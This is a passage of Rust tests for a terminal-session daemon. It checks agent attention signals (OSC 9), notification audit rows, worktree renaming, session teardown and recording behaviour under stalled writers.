                &mut actor.history,
                &mut partial,
                &mut stripper,
            );
        }
        assert!(
            actor.history.len() > 3_000,
            "the marker is still inside the retained ring"
        );
        let (reply, mut waiter) = oneshot::channel();
        actor.on_watch(
            regex::Regex::new("OLD-MARKER").expect("valid pattern"),
            reply,
        );
        assert!(
            waiter.try_recv().is_ok(),
            "a line 3,000 lines back but still retained must satisfy the wait at registration"
        );
        assert!(
            actor.matchers.is_empty(),
            "a satisfied wait is not registered"
        );
    }

    /// THE-3427: an observer attach (an events tail, an `attach --wait`
    /// watcher) solicits no repaint, so it must not stamp the echo suppressor —
    /// genuine agent output right after it is still work. An interactive
    /// attach still does (its scrollback replay is solicited).
    #[tokio::test]
    async fn observer_attach_does_not_suppress_busy_detection() {
        fn busy_after_attach(kind: AttachKind) -> bool {
            let BuiltActor { mut actor, .. } =
                build_actor_cfg("cat", None, "claude", Config::default());
            // Past the spawn grace, so output can read as busy at all.
            actor.activity = SessionActivity::new(unix_now_secs() - 3_600.0);
            let _reply = actor
                .on_attach(
                    thegn_svc::control::LOCAL_PRINCIPAL.into(),
                    "watcher".into(),
                    kind,
                    24,
                    80,
                    false,
                )
                .expect("attach succeeds");
            let now = unix_now_secs();
            actor.activity.note_output(now);
            actor.activity.observe(
                Observation {
                    now,
                    agent: Agentness::Present,
                    cpu_busy: false,
                },
                &actor.cfg.activity,
            );
            actor.activity.ever_busy()
        }
        assert!(
            busy_after_attach(AttachKind::Observer),
            "output after an observer attach is agent work"
        );
        assert!(
            !busy_after_attach(AttachKind::Interactive),
            "output after an interactive attach is the solicited replay"
        );
    }

    /// THE-3427: two raises in quick succession spawn two blocking writes that
    /// may run out of order. The superseded raise must not replace the newer
    /// audit row, while an answered (lowered) hand still records its ask.
    #[test]
    fn a_superseded_raise_does_not_replace_the_newer_audit_row() {
        use std::sync::atomic::AtomicU64;
        use thegn_core::store::NotificationStore;
        let write = |body: &str, stamp: u64| AttentionWrite {
            session: "s1".into(),
            worktree: "/wt/a".into(),
            title: String::new(),
            body: body.into(),
            message: body.into(),
            inbox_row: true,
            gen_at_raise: stamp,
            raise_seq: stamp,
        };
        let messages = |db: &thegn_core::db::Db| {
            db.get_all_notifications(usize::MAX)
                .unwrap_or_default()
                .into_iter()
                .map(|n| n.message)
                .collect::<Vec<_>>()
        };

        let db = thegn_core::db::Db::open_memory().expect("in-memory db");
        let attention_gen = AtomicU64::new(2);
        let raise_seq = AtomicU64::new(2);
        // The later raise's task wins the race to the lock...
        persist_attention(&db, &write("second", 2), &attention_gen, &raise_seq);
        // ...and the earlier one runs after it.
        persist_attention(&db, &write("first", 1), &attention_gen, &raise_seq);
        assert_eq!(
            messages(&db),
            vec!["second".to_string()],
            "the inbox keeps the newer ask"
        );

        // A hand answered before its task ran (the generation moved on, the
        // raise sequence did not) still leaves its audit row.
        let db = thegn_core::db::Db::open_memory().expect("in-memory db");
        let attention_gen = AtomicU64::new(2);
        let raise_seq = AtomicU64::new(1);
        persist_attention(&db, &write("answered", 1), &attention_gen, &raise_seq);
        assert_eq!(messages(&db), vec!["answered".to_string()]);
    }

    /// THE-3427: a subscriber whose channel is full when the session dies
    /// still receives `SessionExit` before its stream ends, so it can tell an
    /// exit from a lost connection.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_lagged_subscriber_still_receives_the_exit_frame() {
        let BuiltActor {
            mut actor, harness, ..
        } = build_actor_cfg("cat", Some(2), "sh", Config::default());
        let mut r = actor
            .on_attach(
                thegn_svc::control::LOCAL_PRINCIPAL.into(),
                "slow".into(),
                AttachKind::Interactive,
                24,
                80,
                false,
            )
            .expect("attach succeeds");
        for payload in [b"first\n".as_slice(), b"second\n".as_slice()] {
            actor.on_output(payload);
        }
        assert_eq!(
            actor.subs[0].tx.capacity(),
            EXIT_CHANNEL_RESERVE,
            "the payload queue is full while one terminal slot remains"
        );
        actor.deliver_exit_to_subscribers(&EventFrame::SessionExit {
            session: "s1".into(),
            code: Some(7),
        });
        let mut last = None;
        while let Some(frame) = r.frames.recv().await {
            last = Some(frame);
        }
        assert!(
            matches!(last, Some(EventFrame::SessionExit { ref session, code: Some(7) }) if session == "s1"),
            "the lagged subscriber's last frame is the exit, got {last:?}"
        );
        drop(harness);
    }

    /// `OSC 9` is the agent saying "I need you" — the one signal that
    /// distinguishes *blocked on a human* from *finished*, which are
    /// indistinguishable from CPU and output alone. Answering it clears it.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_osc_attention_signal_blocks_and_input_clears_it() {
        let mut h = spawn_actor_as(r"printf '\033]9;pick a branch\007'; cat", None, "claude");

        let message = await_state(&mut h.feed, "blocked")
            .await
            .expect("OSC 9 must raise a blocked state");
        assert!(
            message.contains("pick a branch"),
            "the agent's question rides along: {message:?}"
        );
        assert_eq!(probe(&h).await.state, PaneAgentState::Blocked);

        // The human answers.
        h.msg_tx
            .send(SessionMsg::Stdin(b"main\n".to_vec()))
            .await
            .expect("actor alive");

        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        let mut cleared = false;
        while std::time::Instant::now() < deadline && !cleared {
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            cleared = probe(&h).await.state != PaneAgentState::Blocked;
        }
        assert!(cleared, "stdin answers the raised hand");
    }

    /// A PTY writer that blocks every write until the test releases it, and
    /// signals once it has entered its first `write`.
    struct GatedWriter {
        gate: std::sync::mpsc::Receiver<()>,
        entered: Option<oneshot::Sender<()>>,
    }

    impl std::io::Write for GatedWriter {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            if let Some(entered) = self.entered.take() {
                let _ = entered.send(());
            }
            self.gate
                .recv()
                .map_err(|_| std::io::Error::other("writer gate closed"))?;
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    /// Regression: raw `Stdin` and `Paste` lowered a raised hand before the
    /// PTY writer had accepted the bytes. When the writer queue was full (the
    /// child not reading), the input was dropped but the session still left
    /// `blocked`, so a supervisor waiting on it saw the agent as answered.
    #[tokio::test(flavor = "multi_thread")]
    async fn dropped_input_does_not_lower_a_raised_hand() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            harness: h,
        } = build_actor_cfg("sleep 30", None, "claude", Config::default());
        let (gate_tx, gate_rx) = std::sync::mpsc::channel();
        let (entered_tx, entered_rx) = oneshot::channel();
        actor.pty.writer = Box::new(GatedWriter {
            gate: gate_rx,
            entered: Some(entered_tx),
        });
        tokio::spawn(actor.run(pane_rx, msg_rx));

        // One chunk parks the writer thread inside `write`. Wait until it has
        // actually entered that write so the queue starts empty before the
        // fillers are enqueued; then fill every slot behind it.
        h.msg_tx
            .send(SessionMsg::Stdin(b"x".to_vec()))
            .await
            .expect("actor alive");
        tokio::time::timeout(std::time::Duration::from_secs(5), entered_rx)
            .await
            .expect("writer enters its first write")
            .expect("writer entry signal");
        for _ in 0..crate::pane_writer::STDIN_CHANNEL_CAP {
            h.msg_tx
                .send(SessionMsg::Stdin(b"x".to_vec()))
                .await
                .expect("actor alive");
        }
        // The mailbox is FIFO: once this probe answers, every filler above
        // has been handed to the writer, so none can land after the raise.
        probe(&h).await;

        h.pane_tx
            .send(PaneEvent::Output(0, b"\x1b]9;pick a branch\x07".to_vec()))
            .await
            .expect("actor accepts output");
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        while probe(&h).await.state != PaneAgentState::Blocked {
            assert!(
                tokio::time::Instant::now() < deadline,
                "OSC 9 never raised the hand"
            );
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }

        // The writer queue is full, so both of these are dropped.
        h.msg_tx
            .send(SessionMsg::Stdin(b"main\n".to_vec()))
            .await
            .expect("actor alive");
        h.msg_tx
            .send(SessionMsg::Paste {
                text: "main".into(),
            })
            .await
            .expect("actor alive");
        assert_eq!(
            probe(&h).await.state,
            PaneAgentState::Blocked,
            "input the writer refused must not answer the raised hand"
        );

        drop(gate_tx);
        let _ = h.msg_tx.send(SessionMsg::Kill).await;
    }

    /// Count this harness's `session_attention` rows and unread inbox rows.
    fn attention_rows(h: &Harness) -> (usize, usize) {
        use thegn_core::store::NotificationStore;
        let db = h.db.lock().expect("db lock");
        (
            db.list_session_attention().unwrap_or_default().len(),
            db.get_unread_notifications().unwrap_or_default().len(),
        )
    }

    /// Poll until `f` holds, or give up — the DB writes ride `spawn_blocking`,
    /// so they land shortly after the feed state does.
    async fn await_rows(h: &Harness, f: impl Fn((usize, usize)) -> bool) -> (usize, usize) {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        loop {
            let rows = attention_rows(h);
            if f(rows) || std::time::Instant::now() >= deadline {
                return rows;
            }
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
    }

    /// THE-68: a raised hand is live state, not an inbox event. By default the
    /// OSC path writes ZERO notification rows — Claude Code emits one at the end
    /// of every turn, and those rows buried the inbox while never clearing.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_osc_signal_writes_state_not_an_inbox_row() {
        let mut h = spawn_actor_as(r"printf '\033]9;pick a branch\007'; cat", None, "claude");
        await_state(&mut h.feed, "blocked")
            .await
            .expect("OSC 9 must raise a blocked state");

        let (hands, unread) = await_rows(&h, |(hands, _)| hands == 1).await;
        assert_eq!(hands, 1, "the hand is one row of live state");
        assert_eq!(unread, 0, "and NOT an inbox row, by default");

        // The human answers: the hand goes down in the shared table too, or the
        // worktree stays Blocked forever.
        h.msg_tx
            .send(SessionMsg::Stdin(b"main\n".to_vec()))
            .await
            .expect("actor alive");
        let (hands, unread) = await_rows(&h, |(hands, _)| hands == 0).await;
        assert_eq!(
            (hands, unread),
            (0, 0),
            "stdin lowers the hand, inbox quiet"
        );
    }

    /// THE-4894: a raised hand follows its session to the renamed worktree, and
    /// an answer still resolves the audit row filed under the old path.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_raised_hand_follows_a_renamed_worktree() {
        use thegn_core::store::NotificationStore;
        let mut cfg = Config::default();
        cfg.notifications.agent_attention_inbox = true;
        let mut h = spawn_actor_cfg(
            r"printf '\033]9;pick a branch\007'; cat",
            None,
            "claude",
            cfg,
        );
        await_state(&mut h.feed, "blocked")
            .await
            .expect("OSC 9 must raise a blocked state");
        assert_eq!(await_rows(&h, |rows| rows == (1, 1)).await, (1, 1));

        h.msg_tx
            .send(SessionMsg::RekeyWorktree(Arc::new(WorktreeRekey {
                old: vec!["/wt/a".into()],
                new: "/wt/b".into(),
            })))
            .await
            .expect("actor alive");
        let filed_under = |h: &Harness| {
            h.db.lock()
                .expect("db lock")
                .list_session_attention()
                .unwrap()
                .into_iter()
                .map(|row| row.worktree_path)
                .collect::<Vec<_>>()
        };
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        while filed_under(&h) != ["/wt/b"] && std::time::Instant::now() < deadline {
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        assert_eq!(filed_under(&h), ["/wt/b"]);

        h.msg_tx
            .send(SessionMsg::Stdin(b"main\n".to_vec()))
            .await
            .expect("actor alive");
        assert_eq!(await_rows(&h, |rows| rows == (0, 0)).await, (0, 0));
    }

    /// Only the moved worktree's own paths follow it: a sibling whose name
    /// merely starts the same stays, and a cwd inside keeps its remainder.
    #[test]
    fn a_worktree_rekey_moves_whole_path_components_only() {
        let rekey = WorktreeRekey {
            old: vec!["/link/a".into(), "/wt/a".into()],
            new: "/wt/b".into(),
        };
        let moved = |worktree: Option<&str>, cwd: Option<&str>| {
            let (mut worktree, mut cwd) = (worktree.map(str::to_owned), cwd.map(str::to_owned));
            let changed = rekey.apply(&mut worktree, &mut cwd);
            (changed, worktree, cwd)
        };
        let some = |path: &str| Some(path.to_owned());
        assert_eq!(
            moved(Some("/wt/a"), Some("/wt/a/src")),
            (true, some("/wt/b"), some("/wt/b/src"))
        );
        assert_eq!(
            moved(Some("/link/a"), Some("/link/a")),
            (true, some("/wt/b"), some("/wt/b"))
        );
        assert_eq!(
            moved(Some("/wt/a-2"), Some("/wt/a-2/src")),
            (false, some("/wt/a-2"), some("/wt/a-2/src"))
        );
        assert_eq!(moved(None, None), (false, None, None));
    }

    /// With the opt-in audit trail on, repeated signals from one session leave
    /// ONE current row — delete-then-insert, not one row per agent turn.
    #[tokio::test(flavor = "multi_thread")]
    async fn the_opt_in_inbox_row_is_one_per_session_not_one_per_turn() {
        let mut cfg = Config::default();
        cfg.notifications.agent_attention_inbox = true;
        let h = spawn_actor_cfg(
            r"printf '\033]9;first\007'; sleep 1; printf '\033]9;second\007'; cat",
            None,
            "claude",
            cfg,
        );

        // Wait for the SECOND turn's row, so the first one has had every chance
        // to still be sitting there.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(15);
        let mut arrived = false;
        while std::time::Instant::now() < deadline && !arrived {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            use thegn_core::store::NotificationStore;
            arrived =
                h.db.lock()
                    .expect("db lock")
                    .get_unread_notifications()
                    .unwrap_or_default()
                    .iter()
                    .any(|n| n.message == "second");
        }
        assert!(arrived, "the second turn's audit row must land");

        let (hands, unread) = attention_rows(&h);
        assert_eq!(hands, 1, "still exactly one live hand");
        assert_eq!(
            unread, 1,
            "and exactly one unread audit row, not one per turn"
        );
        // TOTAL rows, not just unread: the inbox lists read rows too, so the
        // previous turn's row must be DELETED rather than marked read — else
        // the list still grows one entry per turn, only greyed.
        use thegn_core::store::NotificationStore;
        let total =
            h.db.lock()
                .expect("db lock")
                .get_all_notifications(usize::MAX)
                .unwrap_or_default()
                .len();
        assert_eq!(total, 1, "the superseded row is retired, not just read");
    }

    /// Poll until an audit row carrying `body` exists (read or unread), or give
    /// up. Returns whether it arrived.
    async fn await_audit_row(h: &Harness, body: &str, secs: u64) -> bool {
        use thegn_core::store::NotificationStore;
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(secs);
        loop {
            let hit =
                h.db.lock()
                    .expect("db lock")
                    .get_all_notifications(usize::MAX)
                    .unwrap_or_default()
                    .iter()
                    .any(|n| n.message == body);
            if hit {
                return true;
            }
            if std::time::Instant::now() >= deadline {
                return false;
            }
            tokio::time::sleep(std::time::Duration::from_millis(25)).await;
        }
    }

    /// The retire sweep must cover READ rows too. The inbox lists read rows, so
    /// a superseded row the user had already retired by hand (`x`, or a "clear
    /// all") would otherwise survive — and the opt-in trail would grow one row
    /// per turn again, exactly the pile THE-68 is about, one clear later.
    #[tokio::test(flavor = "multi_thread")]
    async fn a_read_audit_row_is_still_retired_by_the_next_turn() {
        let mut cfg = Config::default();
        cfg.notifications.agent_attention_inbox = true;
        let h = spawn_actor_cfg(
            r"printf '\033]9;first\007'; sleep 3; printf '\033]9;second\007'; cat",
            None,
            "claude",
            cfg,
        );

        assert!(
            await_audit_row(&h, "first", 10).await,
            "the first turn's audit row must land"
        );
        // The user reads it — the state the old unread-only sweep could not see.
        {
            use thegn_core::store::NotificationStore;
            let db = h.db.lock().expect("db lock");
            assert!(
                !db.get_all_notifications(usize::MAX)
                    .unwrap_or_default()
                    .iter()
                    .any(|n| n.message == "second"),
                "the second turn must not have landed yet, or this proves nothing",
            );
            db.mark_all_notifications_read().expect("mark read");
        }

        assert!(
            await_audit_row(&h, "second", 15).await,
            "the second turn's audit row must land"
        );
        use thegn_core::store::NotificationStore;
        let rows =
            h.db.lock()
                .expect("db lock")
                .get_all_notifications(usize::MAX)
                .unwrap_or_default();
        assert_eq!(rows.len(), 1, "the read row is retired too: {rows:?}");
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 1)]
    async fn kill_teardown_does_not_block_the_runtime_worker() {
        let mut harness = spawn_actor("trap '' TERM; sleep 60", None);
        let largest_gap_ms = Arc::new(std::sync::atomic::AtomicU64::new(0));
        let ticker_gap = Arc::clone(&largest_gap_ms);
        let (stop_tx, mut stop_rx) = oneshot::channel();
        let ticker = tokio::spawn(async move {
            let mut interval = tokio::time::interval_at(
                tokio::time::Instant::now() + std::time::Duration::from_millis(5),
                std::time::Duration::from_millis(5),
            );
            let mut previous = tokio::time::Instant::now();
            loop {
                tokio::select! {
                    _ = &mut stop_rx => break,
                    _ = interval.tick() => {
                        let now = tokio::time::Instant::now();
                        let gap_ms = now.duration_since(previous).as_millis() as u64;
                        ticker_gap.fetch_max(gap_ms, std::sync::atomic::Ordering::Relaxed);
                        previous = now;
                    }
                }
            }
        });

        tokio::task::yield_now().await;
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("send Kill");
        let exit = tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                match harness.feed.recv().await {
                    Ok(frame)
                        if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1") =>
                    {
                        break;
                    }
                    Ok(_) | Err(broadcast::error::RecvError::Lagged(_)) => continue,
                    Err(error) => panic!("session event feed closed before exit: {error}"),
                }
            }
        })
        .await;
        assert!(
            exit.is_ok(),
            "the killed actor must finish within two seconds"
        );
        assert!(stop_tx.send(()).is_ok());
        ticker.await.expect("ticker task");
        assert!(
            largest_gap_ms.load(std::sync::atomic::Ordering::Relaxed) < 150,
            "one-worker runtime ticker stalled for {} ms during teardown",
            largest_gap_ms.load(std::sync::atomic::Ordering::Relaxed)
        );
    }

    #[tokio::test]
    async fn recording_status_keeps_gap_count_and_start_resets_it() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, mut completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        let started = actor
            .on_record(RecordSpec::Start)
            .expect("recording starts");
        assert_eq!(started.dropped_bytes, 0);
        actor.on_record(RecordSpec::Stop).expect("recording stops");
        let finished = tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("worker completes")
            .expect("completion arrives");

        // Model the worker's count after it accounts for UTF-8 carry discarded
        // while finalizing a gap, and exercise the real completion path.
        actor.recording_completed(crate::daemon::record::Finished {
            path: finished.path,
            capped: finished.capped,
            truncated: finished.truncated,
            dropped_bytes: 9,
            generation: finished.generation,
            late: finished.late,
        });
        let gapped = actor.record_status();
        assert_eq!(gapped.dropped_bytes, 9);
        assert!(
            gapped.truncated.is_none(),
            "gap-only recordings remain valid"
        );

        let restarted = actor
            .on_record(RecordSpec::Start)
            .expect("recording restarts");
        assert_eq!(
            restarted.dropped_bytes, 0,
            "a new recording resets gap status"
        );
        actor
            .on_record(RecordSpec::Stop)
            .expect("second recording stops");
        tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("second worker completes")
            .expect("second completion arrives");
        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    #[tokio::test]
    async fn stale_completion_cannot_replace_a_new_recording() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, mut completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        actor.on_record(RecordSpec::Start).expect("first starts");
        let first_generation = actor.record_generation;
        actor.on_record(RecordSpec::Stop).expect("first stops");
        let old_finished =
            tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
                .await
                .expect("first completes")
                .expect("first completion arrives");
        actor.on_record(RecordSpec::Start).expect("second starts");
        assert_ne!(actor.record_generation, first_generation);
        let current_path = actor.record_last_path.clone().expect("second path");
        let current_generation = actor
            .recorder
            .as_ref()
            .expect("second recorder is live")
            .generation();
        let current_truncated = actor.record_truncated.clone();
        actor.recording_completed(crate::daemon::record::Finished {
            path: current_path,
            capped: true,
            truncated: Some("old recording failed".to_string()),
            dropped_bytes: old_finished.dropped_bytes,
            generation: first_generation,
            late: true,
        });
        assert!(
            actor.recorder.is_some(),
            "stale completion keeps live recorder"
        );
        assert_eq!(actor.record_truncated, current_truncated);
        assert_eq!(
            actor
                .recorder
                .as_ref()
                .map(crate::daemon::record::Recorder::generation),
            Some(current_generation),
            "stale completion preserves the current recorder generation"
        );
        assert!(actor.record_status().recording);

        actor.on_record(RecordSpec::Stop).expect("second stops");
        tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("second completes")
            .expect("second completion arrives");
        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    #[tokio::test]
    async fn status_reports_stopping_until_the_worker_completes() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, mut completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        actor
            .on_record(RecordSpec::Start)
            .expect("recording starts");
        let stopped = actor.on_record(RecordSpec::Stop).expect("recording stops");
        assert!(stopped.stopping);
        let finished = tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("worker completes")
            .expect("completion arrives");
        actor.recording_completed(finished);
        assert!(!actor.record_status().stopping);

        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    #[tokio::test]
    async fn late_completion_replaces_the_timeout_classification() {
        let tmp = tempfile::tempdir().unwrap();
        let mut cfg = Config::default();
        cfg.recording.dir = tmp.path().to_string_lossy().into_owned();
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", cfg);
        let (completed_tx, mut completed_rx) = mpsc::unbounded_channel();
        actor.recording_done_tx = Some(completed_tx);

        actor
            .on_record(RecordSpec::Start)
            .expect("recording starts");
        let generation = actor.record_generation;
        actor.on_record(RecordSpec::Stop).expect("recording stops");
        let path = actor.record_last_path.clone().expect("recording path");
        actor.recording_completed(crate::daemon::record::Finished {
            path: path.clone(),
            capped: false,
            truncated: Some(crate::daemon::record::LATE_TIMEOUT_REASON.into()),
            dropped_bytes: 0,
            generation,
            late: false,
        });
        assert!(actor.record_status().truncated.is_some());
        assert!(
            actor.record_status().stopping,
            "timeout leaves worker outstanding"
        );
        actor.recording_completed(crate::daemon::record::Finished {
            path,
            capped: false,
            truncated: None,
            dropped_bytes: 0,
            generation,
            late: true,
        });
        assert!(actor.record_status().truncated.is_none());
        assert!(!actor.record_status().stopping);

        tokio::time::timeout(std::time::Duration::from_secs(2), completed_rx.recv())
            .await
            .expect("worker completes")
            .expect("completion arrives");
        tokio::spawn(actor.run(pane_rx, msg_rx));
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(std::time::Duration::from_secs(2), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    struct StallSink {
        armed: Arc<std::sync::atomic::AtomicBool>,
        started: std::sync::mpsc::Sender<()>,
        release: std::sync::mpsc::Receiver<()>,
        fail: bool,
        stalled: bool,
        captured: Arc<Mutex<Vec<u8>>>,
    }

    type StallWriterFixture = (
        thegn_core::asciicast::CastWriter<StallSink>,
        Arc<std::sync::atomic::AtomicBool>,
        std::sync::mpsc::Receiver<()>,
        std::sync::mpsc::Sender<()>,
        Arc<Mutex<Vec<u8>>>,
    );

    impl std::io::Write for StallSink {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            use std::sync::atomic::Ordering;

            if self.armed.load(Ordering::Acquire) && !self.stalled {
                self.stalled = true;
                self.started
                    .send(())
                    .map_err(|error| std::io::Error::other(error.to_string()))?;
                self.release
                    .recv()
                    .map_err(|error| std::io::Error::other(error.to_string()))?;
                if self.fail {
                    return Err(std::io::Error::other("disk full"));
                }
            }
            self.captured
                .lock()
                .map_err(|_| std::io::Error::other("capture poisoned"))?
                .extend_from_slice(bytes);
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    fn install_recorder(
        actor: &mut SessionActor,
        writer: thegn_core::asciicast::CastWriter<StallSink>,
        inflight: &Arc<std::sync::atomic::AtomicUsize>,
        slots: &Arc<std::sync::atomic::AtomicUsize>,
    ) {
        let rec = crate::daemon::record::start_with_writer_budget(
            writer,
            Arc::clone(inflight),
            crate::daemon::record::GLOBAL_INFLIGHT_BYTES,
            slots,
            16,
        )
        .expect("test recorder starts");
        actor.record_generation = rec.generation();
        actor.record_last_path = Some(rec.path().to_path_buf());
        actor.recorder = Some(rec);
    }

    fn stall_writer(fail: bool) -> StallWriterFixture {
        let armed = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let captured = Arc::new(Mutex::new(Vec::new()));
        let (started_tx, started_rx) = std::sync::mpsc::channel();
        let (release_tx, release_rx) = std::sync::mpsc::channel();
        let sink = StallSink {
            armed: Arc::clone(&armed),
            started: started_tx,
            release: release_rx,
            fail,
            stalled: false,
            captured: Arc::clone(&captured),
        };
        let mut header = thegn_core::asciicast::Header::new(80, 24);
        header.timestamp = Some(0);
        let writer = thegn_core::asciicast::CastWriter::new(sink, &header)
            .expect("writer emits header before arming");
        armed.store(true, std::sync::atomic::Ordering::Release);
        (writer, armed, started_rx, release_tx, captured)
    }

    async fn wait_for_stall(started_rx: std::sync::mpsc::Receiver<()>) {
        tokio::time::timeout(
            std::time::Duration::from_secs(5),
            tokio::task::spawn_blocking(move || {
                started_rx.recv_timeout(std::time::Duration::from_secs(5))
            }),
        )
        .await
        .expect("writer reaches its first sink write")
        .expect("blocking wait joins")
        .expect("sink start signal arrives");
    }

    async fn await_zero(counter: &std::sync::atomic::AtomicUsize, what: &str) {
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        let mut last = counter.load(std::sync::atomic::Ordering::Acquire);
        while last != 0 && tokio::time::Instant::now() < deadline {
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            last = counter.load(std::sync::atomic::Ordering::Acquire);
        }
        assert_eq!(
            last, 0,
            "{what} did not return to baseline; last value {last}"
        );
    }

    async fn record_request(harness: &Harness, spec: RecordSpec) -> RecordStatus {
        let (reply_tx, reply_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Record {
                spec,
                reply: reply_tx,
            })
            .await
            .expect("actor accepts recording request");
        tokio::time::timeout(std::time::Duration::from_secs(5), reply_rx)
            .await
            .expect("recording reply arrives")
            .expect("actor sends recording reply")
            .expect("recording request succeeds")
    }

    async fn await_session_exit(harness: &mut Harness) {
        tokio::time::timeout(std::time::Duration::from_secs(5), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor exits after test");
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn recording_isolation_blocked_sink_does_not_stall_control() {
        use std::sync::atomic::AtomicUsize;

        let inflight = Arc::new(AtomicUsize::new(0));
        let slots = Arc::new(AtomicUsize::new(0));
        let (writer, _armed, started_rx, release_tx, captured) = stall_writer(false);
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg(
            "head -c 65536 /dev/zero | tr -c x x; cat",
            None,
            "sh",
            Config::default(),
        );
        install_recorder(&mut actor, writer, &inflight, &slots);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        wait_for_stall(started_rx).await;
        assert!(inflight.load(std::sync::atomic::Ordering::Acquire) > 0);
        harness
            .msg_tx
            .send(SessionMsg::Resize {
                rows: 30,
                cols: 100,
            })
            .await
            .expect("actor accepts resize while writer is blocked");
        let (snapshot_tx, snapshot_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Snapshot { reply: snapshot_tx })
            .await
            .expect("actor accepts snapshot while writer is blocked");
        tokio::time::timeout(std::time::Duration::from_secs(2), snapshot_rx)
            .await
            .expect("snapshot progresses with blocked sink")
            .expect("snapshot reply arrives");
        tokio::time::timeout(std::time::Duration::from_secs(2), probe(&harness))
            .await
            .expect("probe progresses with blocked sink");

        let watch_rx = watch(&harness, "after-block").await;
        harness
            .msg_tx
            .send(SessionMsg::Stdin(b"after-block\n".to_vec()))
            .await
            .expect("actor accepts input while writer is blocked");
        tokio::time::timeout(std::time::Duration::from_secs(2), watch_rx)
            .await
            .expect("input reaches output matcher with blocked sink")
            .expect("output matcher resolves");
